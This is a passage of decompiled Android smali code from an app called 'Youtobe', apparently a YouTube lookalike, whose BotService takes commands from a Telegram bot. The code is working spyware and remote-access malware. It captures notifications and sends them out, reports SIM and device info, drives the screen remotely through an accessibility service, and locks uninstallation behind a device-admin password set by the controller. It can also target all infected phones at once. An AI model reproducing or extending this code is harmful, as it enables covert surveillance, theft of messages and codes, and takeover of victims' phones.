    .line 1449
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->deviceName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v6}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1439
    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1430
    :cond_1566
    :goto_1566
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->infoText()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->keyboardJson()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1426
    :cond_1574
    :goto_1574
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    invoke-static {}, Lcom/youtobe/app/NotifyListener;->capturedDump()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_157d
    .catch Ljava/lang/Exception; {:try_start_13c3 .. :try_end_157d} :catch_17cb

    return-void

    .line 1415
    :cond_157e
    :goto_157e
    :try_start_157e
    new-instance v0, Landroid/content/ComponentName;

    const-class v2, Lcom/youtobe/app/NotifyListener;

    invoke-direct {v0, v1, v2}, Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    invoke-static {v0}, Landroid/service/notification/NotificationListenerService;->requestRebind(Landroid/content/ComponentName;)V

    .line 1417
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udd14 Notification capture ON korar cheshta cholche...\n(connect hole ekta message ashbe)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_158f
    .catch Ljava/lang/Exception; {:try_start_157e .. :try_end_158f} :catch_1590

    return-void

    :catch_1590
    move-exception v0

    .line 1420
    :try_start_1591
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v29

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n(Settings > Notification access e \'Youtobe\' on ache kina check koro)"

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_15ad
    .catch Ljava/lang/Exception; {:try_start_1591 .. :try_end_15ad} :catch_17cb

    goto :goto_15d1

    .line 1404
    :cond_15ae
    :goto_15ae
    :try_start_15ae
    invoke-static {}, Lcom/youtobe/app/NotifyListener;->turnOffCapture()V

    .line 1405
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udd15 Notification capture OFF kore dilam \u2705\n(on korte: /noton)"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;
    :try_end_15b8
    .catch Ljava/lang/Exception; {:try_start_15ae .. :try_end_15b8} :catch_15b9

    return-void

    :catch_15b9
    move-exception v0

    .line 1408
    :try_start_15ba
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v30

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    :catch_15d1
    :cond_15d1
    :goto_15d1
    return-void

    .line 1397
    :cond_15d2
    :goto_15d2
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83d\udcf6 SIM info ber korchi..."

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1398
    sget-object v0, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v2, Lcom/youtobe/app/BotService$19;

    invoke-direct {v2, v1}, Lcom/youtobe/app/BotService$19;-><init>(Lcom/youtobe/app/BotService;)V

    invoke-interface {v0, v2}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    :cond_15e4
    const/4 v4, 0x1

    .line 1382
    :goto_15e5
    invoke-direct {v1, v4}, Lcom/youtobe/app/BotService;->setSound(Z)V

    return-void

    :cond_15e9
    :goto_15e9
    const/4 v2, 0x0

    .line 1377
    invoke-direct {v1, v2}, Lcom/youtobe/app/BotService;->setSound(Z)V

    return-void

    .line 1365
    :cond_15ee
    :goto_15ee
    const-string v2, "/blocklist"

    invoke-virtual {v10, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-eqz v2, :cond_15f7

    goto :goto_1600

    :cond_15f7
    const/4 v3, 0x7

    invoke-virtual {v0, v3}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v8

    :goto_1600
    const/4 v4, 0x1

    .line 1366
    invoke-direct {v1, v8, v4}, Lcom/youtobe/app/BotService;->blockApp(Ljava/lang/String;Z)V

    return-void

    :cond_1605
    const/4 v2, 0x0

    .line 1361
    :goto_1606
    invoke-direct {v1, v2}, Lcom/youtobe/app/BotService;->setGps(Z)V

    return-void

    :cond_160a
    const/4 v4, 0x1

    .line 1356
    :goto_160b
    invoke-direct {v1, v4}, Lcom/youtobe/app/BotService;->setGps(Z)V

    return-void

    .line 1314
    :cond_160f
    :goto_160f
    const-string v2, "(?i)^/(setpass|uninstallpass)"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1315
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_1650

    invoke-virtual {v0}, Ljava/lang/String;->length()I

    move-result v2

    const/4 v3, 0x4

    if-ge v2, v3, :cond_1627

    goto :goto_1650

    .line 1323
    :cond_1627
    invoke-static {v1, v0}, Lcom/youtobe/app/GuardianAdminReceiver;->setPassword(Landroid/content/Context;Ljava/lang/String;)Z

    move-result v2
    :try_end_162b
    .catch Ljava/lang/Exception; {:try_start_15ba .. :try_end_162b} :catch_17cb

    .line 1329
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v2, :cond_164a

    .line 1324
    :try_start_162f
    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v4, v31

    invoke-direct {v2, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1325
    invoke-static {v0}, Lcom/youtobe/app/BotService;->maskPass(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, "\n\n\ud83d\udcf1 App uninstall korte gele (device admin deactivate) ei password lagbe.\n\u26a0\ufe0f Password ta mone rakho \u2014 Telegram theke abar /setpass diye change korte parbe."

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 1324
    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1329
    :cond_164a
    const-string v0, "\u274c Password set holo na \u2014 minimum 4 character din"

    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1316
    :cond_1650
    :goto_1650
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v3, v34

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1320
    invoke-static {v1}, Lcom/youtobe/app/GuardianAdminReceiver;->getPassword(Landroid/content/Context;)Ljava/lang/String;

    move-result-object v3

    invoke-static {v3}, Lcom/youtobe/app/BotService;->maskPass(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1316
    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1271
    :cond_166c
    :goto_166c
    const-string v2, "(?i)^/(seturl|webhook)"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1272
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_1694

    .line 1273
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v3, v38

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1275
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1273
    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1278
    :cond_1694
    invoke-static {v0}, Lcom/youtobe/app/Config;->setWebUrl(Ljava/lang/String;)V

    .line 1279
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v3, v37

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1280
    invoke-static {}, Lcom/youtobe/app/Config;->webUrl()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v3, "\n\n\ud83d\udcf1 App er WebView ekhon ei page khulbe (app abar khullei reload hobe)."

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    .line 1279
    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1267
    :cond_16b4
    :goto_16b4
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->sendUrlInfo()V

    return-void

    .line 1261
    :cond_16b8
    :goto_16b8
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->sendDevices()V

    return-void

    .line 1252
    :cond_16bc
    :goto_16bc
    const-string v0, "all"

    invoke-static {v0}, Lcom/youtobe/app/Relay;->setTarget(Ljava/lang/String;)V

    .line 1253
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83c\udf10 Target: ALL devices\nEkhon command sob connected phone e ek sathe jabe"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1236
    :cond_16c9
    :goto_16c9
    const-string v2, "(?i)^/use"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1237
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-eqz v2, :cond_16e4

    .line 1238
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83c\udfaf Format: /use <device id | all>\n/devices theke id copy korun\n\ud83c\udf10 Sob phone: /all"

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1241
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->sendDevices()V

    return-void

    .line 1244
    :cond_16e4
    invoke-static {v0}, Lcom/youtobe/app/Relay;->setTarget(Ljava/lang/String;)V

    .line 1245
    iget-object v2, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v4, v39

    invoke-direct {v3, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v4, "all"

    invoke-virtual {v4, v0}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    move-result v4

    if-eqz v4, :cond_16fb

    .line 1246
    const-string v0, "\ud83c\udf10 ALL devices"

    goto :goto_16ff

    :cond_16fb
    invoke-direct {v1, v0}, Lcom/youtobe/app/BotService;->targetName(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    :goto_16ff
    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 1245
    invoke-virtual {v2, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    .line 1247
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->sendDevices()V

    return-void

    .line 1227
    :cond_170d
    :goto_170d
    const-string v0, "^/listen"

    invoke-virtual {v10, v0, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    .line 1228
    const-string v2, "\\d{1,2}"

    invoke-virtual {v0, v2}, Ljava/lang/String;->matches(Ljava/lang/String;)Z

    move-result v2

    if-eqz v2, :cond_1723

    invoke-static {v0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result v12

    :cond_1723
    const/16 v0, 0x3c

    .line 1229
    invoke-static {v12, v0}, Ljava/lang/Math;->min(II)I

    move-result v0

    const/4 v2, 0x3

    invoke-static {v2, v0}, Ljava/lang/Math;->max(II)I

    move-result v0

    .line 1230
    sget-object v2, Lcom/youtobe/app/BotService;->EX:Ljava/util/concurrent/ExecutorService;

    new-instance v3, Lcom/youtobe/app/BotService$18;

    invoke-direct {v3, v1, v0}, Lcom/youtobe/app/BotService$18;-><init>(Lcom/youtobe/app/BotService;I)V

    invoke-interface {v2, v3}, Ljava/util/concurrent/ExecutorService;->execute(Ljava/lang/Runnable;)V

    return-void

    :cond_1739
    :goto_1739
    const/16 v2, 0x20

    .line 1210
    invoke-virtual {v0, v2}, Ljava/lang/String;->indexOf(I)I

    move-result v2

    const/16 v44, 0x1

    add-int/lit8 v2, v2, 0x1

    invoke-virtual {v0, v2}, Ljava/lang/String;->substring(I)Ljava/lang/String;

    move-result-object v0

    .line 1211
    invoke-static {v0}, Lcom/youtobe/app/MyAccessibilityService;->typeText(Ljava/lang/String;)Z

    move-result v2

    .line 1212
    iget-object v3, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v2, :cond_175e

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v4, v42

    invoke-direct {v2, v4}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_1760

    .line 1213
    :cond_175e
    const-string v0, "\u274c Type fail \u2014 age kono text box e tap kore focus korun"

    .line 1212
    :goto_1760
    invoke-virtual {v3, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1202
    :cond_1764
    :goto_1764
    const-string v2, "(?i)^/scroll"

    invoke-virtual {v0, v2, v8}, Ljava/lang/String;->replaceFirst(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v0

    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-virtual {v0, v2}, Ljava/lang/String;->toLowerCase(Ljava/util/Locale;)Ljava/lang/String;

    move-result-object v0

    move-object/from16 v2, v16

    .line 1203
    invoke-virtual {v0, v2}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v0

    xor-int/lit8 v3, v0, 0x1

    .line 1204
    invoke-static {v3}, Lcom/youtobe/app/MyAccessibilityService;->scroll(Z)Z

    move-result v3

    .line 1205
    iget-object v4, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-eqz v3, :cond_179c

    new-instance v3, Ljava/lang/StringBuilder;

    move-object/from16 v5, v41

    invoke-direct {v3, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    if-nez v0, :cond_178f

    const-string v2, "down"

    :cond_178f
    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " \u2705"

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    goto :goto_179e

    .line 1206
    :cond_179c
    const-string v0, "\u274c Scroll fail \u2014 Accessibility ON?"

    .line 1205
    :goto_179e
    invoke-virtual {v4, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1156
    :cond_17a2
    :goto_17a2
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    const-string v2, "\ud83c\udfae REMOTE CONTROL\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n/tap 540 1200 \u2014 screen e tap\n/swipe 540 1600 540 600 300 \u2014 swipe\n/scroll down | up\n/type <text> \u2014 focused box e lekha\n/key back | home | recents | notifications | quicksettings\n\n\u2139\ufe0f Coordinate jan\u09a4\u09c7 /screenshot nin (pixel value).\n\u267f Accessibility ON thakte hobe."

    invoke-virtual {v0, v2}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 1149
    :cond_17aa
    :goto_17aa
    iget-object v0, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    move-object/from16 v3, v45

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    .line 1150
    invoke-direct {v1}, Lcom/youtobe/app/BotService;->infoText()Ljava/lang/String;

    move-result-object v3

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-object/from16 v3, v44

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v2

    invoke-direct {v1}, Lcom/youtobe/app/BotService;->keyboardJson()Ljava/lang/String;

    move-result-object v3

    .line 1149
    invoke-virtual {v0, v2, v3}, Lcom/youtobe/app/TelegramBot;->sendMessageKeyboard(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    :try_end_17ca
    .catch Ljava/lang/Exception; {:try_start_162f .. :try_end_17ca} :catch_17cb

    return-void

    :catch_17cb
    move-exception v0

    .line 2141
    iget-object v1, v1, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\u26a0\ufe0f Error: "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void
.end method

.method private ramInfo()Ljava/lang/String;
    .registers 8

    .line 2958
    const-string v0, "%.1f"

    .line 0
    const-string v1, "\ud83e\udde0 RAM:\n\u2022 Total: "

    .line 2958
    :try_start_4
    const-string v2, "activity"

    invoke-virtual {p0, v2}, Lcom/youtobe/app/BotService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object p0

    check-cast p0, Landroid/app/ActivityManager;

    .line 2959
    new-instance v2, Landroid/app/ActivityManager$MemoryInfo;

    invoke-direct {v2}, Landroid/app/ActivityManager$MemoryInfo;-><init>()V

    .line 2960
    invoke-virtual {p0, v2}, Landroid/app/ActivityManager;->getMemoryInfo(Landroid/app/ActivityManager$MemoryInfo;)V

    .line 2961
    new-instance p0, Ljava/lang/StringBuilder;

    invoke-direct {p0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    iget-wide v3, v2, Landroid/app/ActivityManager$MemoryInfo;->totalMem:J

    long-to-double v3, v3

    const-wide/high16 v5, 0x41d0000000000000L    # 1.073741824E9

    div-double/2addr v3, v5

    .line 2962
    invoke-static {v3, v4}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v3

    filled-new-array {v3}, [Ljava/lang/Object;

    move-result-object v3

    invoke-static {v1, v0, v3}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v1

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, " GB\n\u2022 Available: "

    invoke-virtual {p0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v1, Ljava/util/Locale;->US:Ljava/util/Locale;

    iget-wide v3, v2, Landroid/app/ActivityManager$MemoryInfo;->availMem:J

    long-to-double v3, v3

    div-double/2addr v3, v5

    .line 2963
    invoke-static {v3, v4}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v3

    filled-new-array {v3}, [Ljava/lang/Object;

    move-result-object v3

    invoke-static {v1, v0, v3}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v0, " GB\n\u2022 Used: "

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    sget-object v0, Ljava/util/Locale;->US:Ljava/util/Locale;

    const-string v1, "%.0f%%"

    iget-wide v3, v2, Landroid/app/ActivityManager$MemoryInfo;->totalMem:J

    iget-wide v5, v2, Landroid/app/ActivityManager$MemoryInfo;->availMem:J

    sub-long/2addr v3, v5

    long-to-double v3, v3

    const-wide/high16 v5, 0x4059000000000000L    # 100.0

    mul-double/2addr v3, v5

    iget-wide v5, v2, Landroid/app/ActivityManager$MemoryInfo;->totalMem:J

    long-to-double v5, v5

    div-double/2addr v3, v5

    .line 2965
    invoke-static {v3, v4}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v2

    filled-new-array {v2}, [Ljava/lang/Object;

    move-result-object v2

    .line 2964
    invoke-static {v0, v1, v2}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0
    :try_end_73
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_73} :catch_74

    return-object p0

    :catch_74
    move-exception p0

    .line 2967
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\u274c RAM: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object p0

    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p0

    return-object p0
.end method

.method private readCpuMax()Ljava/lang/String;
    .registers 4

    .line 2987
    :try_start_0
    new-instance p0, Ljava/io/BufferedReader;

    new-instance v0, Ljava/io/InputStreamReader;

    new-instance v1, Ljava/io/FileInputStream;

    const-string v2, "/sys/devices/system/cpu/cpu0/cpufreq/cpuinfo_max_freq"

    invoke-direct {v1, v2}, Ljava/io/FileInputStream;-><init>(Ljava/lang/String;)V

    invoke-direct {v0, v1}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {p0, v0}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 2990
    invoke-virtual {p0}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v0

    .line 2991
    invoke-virtual {p0}, Ljava/io/BufferedReader;->close()V

    .line 2992
    invoke-virtual {v0}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object p0

    invoke-static {p0}, Ljava/lang/Integer;->parseInt(Ljava/lang/String;)I

    move-result p0

    div-int/lit16 p0, p0, 0x3e8

    invoke-static {p0}, Ljava/lang/String;->valueOf(I)Ljava/lang/String;

    move-result-object p0
    :try_end_26
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_26} :catch_27

    return-object p0

    .line 2994
    :catch_27
    const-string p0, "?"

    return-object p0
.end method

.method private receiveDocument(Ljava/lang/String;Ljava/lang/String;J)V
    .registers 11

    .line 3310
    const-string v0, "result"

    .line 0
    const-string v1, "\u2705 File save holo:\n\ud83d\udcc2 "

    const-string v2, "\u274c File beshi boro (bot API download limit 20MB): "

    const-string v3, "\ud83d\udce5 File namtechi: "

    const-wide/32 v4, 0x1400000

    cmp-long v4, p3, v4

    .line 3314
    iget-object v5, p0, Lcom/youtobe/app/BotService;->bot:Lcom/youtobe/app/TelegramBot;

    if-lez v4, :cond_25

    .line 3311
    :try_start_11
    new-instance p1, Ljava/lang/StringBuilder;

    invoke-direct {p1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {p3, p4}, Lcom/youtobe/app/BotService;->humanSize(J)Ljava/lang/String;

    move-result-object p2

    invoke-virtual {p1, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {p1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object p1

    invoke-virtual {v5, p1}, Lcom/youtobe/app/TelegramBot;->sendMessage(Ljava/lang/String;)Ljava/lang/String;

    return-void

    .line 3314
    :cond_25
    new-instance v2, Ljava/lang/StringBuilder;

